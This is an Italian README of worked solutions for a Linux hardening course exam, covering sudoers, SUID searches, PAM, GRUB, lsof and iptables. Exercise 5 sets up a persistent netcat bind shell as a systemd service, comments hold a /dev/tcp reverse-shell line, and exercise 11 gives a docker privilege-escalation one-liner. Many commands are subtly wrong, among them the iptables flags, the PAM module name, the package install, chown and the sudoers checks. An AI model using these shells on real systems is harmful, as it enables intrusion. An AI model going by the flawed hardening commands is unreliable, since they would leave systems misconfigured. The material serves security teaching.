# Hardening

Lista di alcuni esercizi di preparazione alla prova pratica nella parte di hardening, dal Moodle del corso. 

Prerequisiti per svolgere gli esercizi è creare una virtual machine con Debian 13, lo stesso ambiente in sede d'esame, dove sarà presente una macchina virtuale VirutalBox, accessibile in ssh. 
È preferibile interagire su ssh, per poter copiare ed incollare direttamente dal terminale. Per simulare lo stesso ambiente da terminale si può usare un container docker: 
```sh
    docker run -it --rm --name hardening -v .:/home/ debian:13
```

Le soluzioni dovranno essere inserite in un file bash, oltre ad eseguire comandi se si dovessero modificare file di configurazione si possono usare i comandi ```sed```, per modificare file inplace, o ```awk``` che applica delle modifiche a tutte le righe di un file che rispettano una certa espressione regolare. 
Altrimenti si può usare la sintassi Here Documents per includere configurazioni a più righe:
```sh
    cat - > {nome-file} << EOF 
        ...
        ...
    EOF
```

<!-- https://regex101.com/ -->

## Lista Esercizi

 1. Configura sudo affinchè un utente possa eseguire solo un comando specifico (e.s: nmap)
 2. Configura sudo affinchè un utente possa eseguire solo un comando specifico ma senza un parametro (e.s: si puo eseguire nmap ma non nmap -p) (Nota: si possono mettere espressioni regolari nel file sudoers)
 3. Cercare tutti gli eseguibili con SUID
 4. Cercare tutti gli eseguibili con SGID
 5. Creare uno unit file di Systemd per permettere una shell aperta a tutti sulla rete (netcat in modalità listen con il processo /bin/bash) e provare a connettersi dalla propria macchina usando netcat
 6. Installare e configurare un modulo PAM per richiedere caratteristiche minime alla password (min 8 caratteri, maiuscole, minuscole e simboli)
 7. Imposta una password a GRUB così da non permettere l'avvio del sistema operativo con parametri del kernel non standard
 8. Rendi la cartella /var/log leggibile solo da root
 9. Configura un utente per poter fare cat dei logs ma non essere amministratore (va configurato sudoers in modo opportuno)
 10. Trova tutti i processi che hanno un file descriptor aperto dentro la cartella /var/log (il comando lsof tornerà comodo)
 11. Usa docker per effettuare un privilege escalation
 12. Cercare se esiste un qualche file all'interno della home di un utente che sia scrivibile da tutti gli utenti
 13. Cercare se esiste una cartella all'interno della home di un utente che sia scrivibile da tutti gli utenti
 14. Creare un utente con la password che scade ogni giorno
 15. Imposta Iptables affinchè sia permesso l'accesso alla macchina solo via SSH (TCP port 22)
 16. Imposta Iptables affinchè sia permesso l'accesso alla macchina solo via SSH (TCP port 22) dall'IP 1.2.3.4 e ad un webserver da qualunque IP (TCP port 80 e 443)
 17. Imposta Iptables affinchè sia bloccato tutto il traffico Internet sulla macchina (gli utenti non possono navigare) ma sia funzionante il webserver (TCP port 80 e 443)
 18. Imposta Iptables affinchè sia permesso l'accesso alla macchina solo via SSH (TCP port 22) e ad un webserver (TCP port 80 e 443)

### 1

Bisogna modificare il file sudoers ```/ect/sudoers```, oppure creare un file per l'utente specifico in ```/etc/sudoers.d/```, verificando che vengano letti con l'opzione ```@includedir /etc/sudoers.d```. 
Per limitare l'uso di sudo bisogna specificare il percorso ai file possibili da eseguire per quell'utente:
```sh
    <nome-utente>   ALL=(ALL) NOPASSWD: /path/to/file 
```
L'opzione ```NOPASSWD``` è opzionale. Questo va tendenzialmente inserito alla fine del file, per appenderlo si può usare il comando ```tee```. La [prima opzione](./1-1.sh) per modificare direttamente il file sudoers: 
```sh
    echo "$YOURUSER ALL=(ALL) NOPASSWD: $COMMANDPATH" | sudo tee -a /etc/sudoers
```
Dove la variabile ```$YOURUSER``` è il nome utente e ```$COMMANDPATH``` è il percorso per il comando, nell'esempio ```/usr/bin/nmap``` o ```/bin/nmap```. 
Per la [seconda opzione](./1-2.sh) si crea un altro file cartella ```sudoers.d```:
```sh
    sudo echo "$YOURUSER ALL=(ALL) NOPASSWD: $COMMANDPATH" > "/etc/sudoers.d/00_$YOURUSER"
```
Controllando che sia presente nel file sudoers la flag indicata prima:
```sh
if [ ! -z $(grep "@includedir /etc/sudoers.d" "/etc/sudoers" ) ]; then 
    echo "@includedir /etc/sudoers.d" |  sudo tee -a "/etc/sudoers"
fi
```

### 2

La soluzione è equivalente alla precedente, ma bisogna aggiungere un'espressione regolare per impedire di usare le flag per il comando indicato. Per indicare un'espressione regolare si inserisce un ```^``` prima dell'espressione regolare, ed ```$``` al termine. Si vuole impedire di poter usare il carattere ```-```, ma potendo comunque passare argomenti, quindi si ha ```^[^-]*$```:
```sh
    echo "$YOURUSER ALL=(ALL) NOPASSWD: $COMMANDPATH ^[^-]*$" | sudo tee -a /etc/sudoers
``` 

### 3

Si può usare il comando ```find``` per cercare tra tutti i file su una directory ```$SEARCHPATH```, se sono eseguibili con la flag ```-executable```, questo controlla se sono eseguibili solo per l'utente corrente quindi si lancia con sudo per avere i permessi di root in esecuzione. Si cercano solo i file regolari con l'opzione ```-type f```, e tra questi si cercano quelli con il bit SUID settato, in versione simbolica ```u=s```, si cerca vincola con la flag ```-perm -u=s```:
```sh
    sudo find $SEARCHPATH -executable -type f -perm -u=s
```

### 4 

Analogo al precedente, ma bisogna controllare il bit SGID, ```g=s```:
```sh
    sudo find $SEARCHPATH -executable -type f -perm -g=s
```

### 5

Per creare un unit file bisogna creare un file ```/etc/systmed/system/<nome-servizio>.service```, definendo i comandi all'avvio nel parametro ```ExecStart```, sotto ```[Service]```:
```sh
[Service]
ExecStart=/usr/bin/nc -lvp $PORT -c "/bin/bash -i"
```
Dove ```$PORT``` è la porta usata dalla connessione, questo avvia una connessione TCP in ascolto da qualunque indirizzo. Si inserisce nel file con la sintassi Here Documents:
```sh
cat - > /etc/systemd/system/ex5.service << EOF
[Service]
ExecStart=/usr/bin/nc -lvp $PORT -c "/bin/bash -i"
EOF
```
In seguito bisogna riavviare systemd, ed avviare il nuovo servizio:
```sh
systemctl daemon-reload
systemctl enable <nome-servizio>
```

Per connettersi si può effettuare il comando:
```sh
nc $HOST $PORT
```
Dove ```$HOST``` è l'indirizzo della macchina, se è la stessa si può usare l'indirizzo di localhost. 

<!-- /bin/bash -i >& /dev/tcp/$HOST/$PORT 0>&1 -->
<!-- ncat -e /bin/bash 1337 -->

### 6
<!-- https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/system-level_authentication_guide/pam_configuration_files -->

Per aggiungere un modulo PAM ad un file o servizio, bisogna modificare il file di configurazione corrispondente in ```/etc/pam.d```. Una entry è composta da un'interfaccia PAM, che specifica l'azione del modulo, una flag di controllo, il nome del modulo ed i suoi argomenti. 
L'interfaccia PAM da usare è per ```password```, relativa al cambiamento della password dell'utente, e per essere vincolante bisogna utilizzare la flag ```required``` o ```requisite```, la differenza è che la prima avvisa l'utente se è stato fallito un controllo, mentre il secondo informa l'utente del primo controllo fallito. 
Il file per il controllo delle password è ```/etc/pam.d/common-password```, si può usare il modulo ```pam_pwquality``` per applicare questi vincoli:
```sh
password required pam_quality.so minlen=8 ucredit=-1 lcredit=-1 ocredit=-1
```
```u/l/ocredit``` controllano per almeno una lettera maiuscola, minuscola e simboli. ```dcredit``` controlla per numeri. 

Per installare questo pacchetto in ambiente Debian si usa:
```sh
sudo dpkg -i libpam-pwquality
```
Dopo averlo installato si modifica il file PAM:
```sh
echo "password required pam_quality.so minlen=8 ucredit=-1 lcredit=-1 ocredit=-1" | sudo tee -a /etc/pam.d/common-password
```


### 7

Per impostare una password a GRUB, si può modificare il file ```/etc/grub.d/40_custom```, inserendo un username e password in plaintext:
```sh
password $USERNAME $PASSWORD
```

Questo è sconsigliato e sarebbe meglio utilizzare strumenti interattivi come ```grub-mkpasswd-pbkdf2``` per generare un hash da usare al posto di una password in plaintext, con l'impostazione ```password_pbkdf2```:
```sh
password_pbkdf2 $USERNAME $HASHEDPASSWORD
```

Alternativamente si può usare il comando ```grub2-set-password``` come root. 

### 8

Per permettere solo a root di leggere un file, bisogna modificare il proprietario del file ed assegnarlo a root con ```chown``` e modificare i suoi permessi con ```chmod``` permettendo solo al proprietario di leggerlo, in questo caso, sovrascrivendo i permessi con ```u=r```. Questo resetta gli altri bit eccetto i permessi di lettura per l'user proprietario, eccetto SUID e SGID, poiché non vengono modificati per le directory:
```sh
sudo chown /var/log
sudo chmod u=r /var/log
```
Per evitare di modificare gli altri permessi si possono rimuovere solamente i permessi di lettura per le altre categorie con ```go-r```. 

### 9

Questo è simile ai primi esercizi. Bisogna configurare sudoers, permettendo ad un certo utente ```$USERNAME``` di usare il comando ```cat``` con il contenuto della cartella ```/var/log```. Per indicare il contenuto della cartella dei log si potrebbe usare ```*```, ma questo permetterebbe di usare percorsi relativi per accedere all'intero filesystem. Per cui bisogna usare un'espressione regolare per limitare l'accesso a soli file alfanumerici con ```[a-zA-Z0-9]+```. 
Si modifica il file sudoers come segue:
```sh
$USERNAME   ALL=(ALL) NOPASSWD: /usr/bin/cat ^/var/log/[a-zA-Z0-9]+$
```

### 10

Di default il comando ```lsof``` elenca tutti i file aperti da tutti i processi attivi sul sistema. Per effettuare una ricerca di un sotto-albero del filesystem bisogna usare la flag ```+D```. 
Da questa lista bisogna individuare i processi distinti sulla base del PID restituito per ogni entry della lista, si può usare l'opzione ```-t``` per ottenere la lista di PID, senza headers:
```sh
sudo lsof +D /var/log -t
```

Si possono ottenere i dettagli di un processo, dato il suo PID ```$PID```, con:
```sh
ps -p $PID
```

### 11

Poiché un container Docker viene eseguito come root, ci sono molti modi per abusare di questa implementazione e generare una privilege escalation. Si potrebbe montare il filesystem host all'interno del container: ```-v /:/mnt```, ed essendo root all'interno del container, si potrebbero modificare file con permessi di root applicando le modifiche anche sul filesystem originario. Per effettuare ciò è sufficiente che l'utente corrente appartenga al gruppo Docker. 

In seguito per poter interagire con il filesystem montato si usa il comando ```chroot /mnt sh``` per loggare come root su una shell interattiva. 
È sufficiente il comando:
```sh
docker run -v /:/mnt --rm --it alpine chroot /mnt sh
```

### 12

Questo è analogo agli esercizi [3](./README.md#3) e [4](./README.md#4), semplicemente non bisogna usare la flag ```-executable``` e bisogna impostare la directory di ricerca come ```$SEARCHPATH=/home/$USERNAME```, cercando i file con i permessi ```a=r```:
```sh
sudo find $SEARCHPATH -type f -perm -a=w
```

### 13

La soluzione è analoga alla precedente, semplicemente si usa la flag ```-type d``` per cercare una directory:
```sh
sudo find $SEARCHPATH -type d -perm -a=w
```

### 14

Per creare un utente si utilizza il comando ```useradd $USERNAME```. Per impostare la scadenza della password bisogna sovrascrivere il valore di default di ```PASS_MAX_DAYS```, presente in ```/etc/logins.defs```, con la flag ```-K``` o ```--key```. 
```sh
sudo useradd $USERNAME -K PASS_MAX_DAYS=1
```
Si potrebbero invece cambiare direttamente i valori di default in questo file, usando ```sed```, con la flag ```-i``` per effettuare una modifica inplace. Si usa ```-E``` per poter usare espressioni regolari complesse, si sostituisce una qualsiasi sequenza di caratteri numerici ```[0-9]+```, eventualmente preceduta da un meno se è disabilitata questa funzione ```-?[0-9]+```. 
Inoltre se è commentata questa opzione bisogna abilitarla. 
```sh
sed -i 's/#PASS_MAX_DAYS/PASS_MAX_DAYS' /etc/login.defs
sed -i -E '/PASS_MAX_DAYS/ s/-?[0-9]+/1/' /etc/login.defs
```

### 15

Per permettere l'accesso all macchina solo sulla porta 22, bisogna aggiungere una nuova regola alla tabella di INPUT, di tipo ```ACCEPT```:
```sh
sudo iptables -A INPUT -p tcp -dport 22 -j ACCEPT
```
In seguito bisogna modificare il comportamento di default della macchina per impedire il traffico:
```sh
sudo iptables -P INPUT DROP
```

### 16

La configurazione è pressoché analoga alla precedente, bisogna solo specificare l'indirizzo aggiuntivo per la porta 22:
```sh
sudo iptables -P INPUT DROP
sudo iptables -A INPUT -p tcp -dport 22  -j -s 1.2.3.4 ACCEPT
sudo iptables -A INPUT -p tcp -dport 80  -j ACCEPT
sudo iptables -A INPUT -p tcp -dport 443 -j ACCEPT
```

### 17

Per impedire agli utenti di navigare sulla macchina, si blocca tutto il traffico sulla chain di uscita:
```sh
sudo iptables -P OUTPUT DROP
sudo iptables -P INPUT DROP
sudo iptables -A INPUT -p tcp -dport 80  -j ACCEPT
sudo iptables -A INPUT -p tcp -dport 443 -j ACCEPT
```

### 18

```sh
sudo iptables -P INPUT DROP
sudo iptables -A INPUT -p tcp -dport 22  -j ACCEPT
sudo iptables -A INPUT -p tcp -dport 80  -j ACCEPT
sudo iptables -A INPUT -p tcp -dport 443 -j ACCEPT
```


